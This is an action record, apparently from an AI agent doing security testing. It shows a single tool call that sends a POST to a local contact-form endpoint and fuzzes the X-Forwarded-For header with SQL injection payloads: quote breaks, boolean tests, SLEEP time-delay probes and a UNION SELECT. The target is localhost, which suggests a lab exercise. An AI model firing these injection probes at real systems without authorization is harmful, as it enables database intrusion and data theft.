# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"content-type":"application/x-www-form-urlencoded","form":{"email":"e@t.com","fullname":"a","phone":"1","subject":"s"},"fuzztag":true,"headers":{"X-Forwarded-For":"{{params(p)}}"},"max-body-size":60,"max-requests":8,"method":"POST","redirect-times":0,"timeout":25,"url":"http://127.0.0.1:33084/send.php","variables":{"p":["1.2.3.4","1.2.3.4'","1.2.3.4\"","1.2.3.4' AND '1'='1","1.2.3.4' AND '1'='2","1.2.3.4' AND SLEEP(3)-- -","0.0.0.0' UNION SELECT 1,2,3,4-- -","1.2.3.4'||(SELECT SLEEP(3))||'"]}},"identifier":"probe_xff_header"}
```

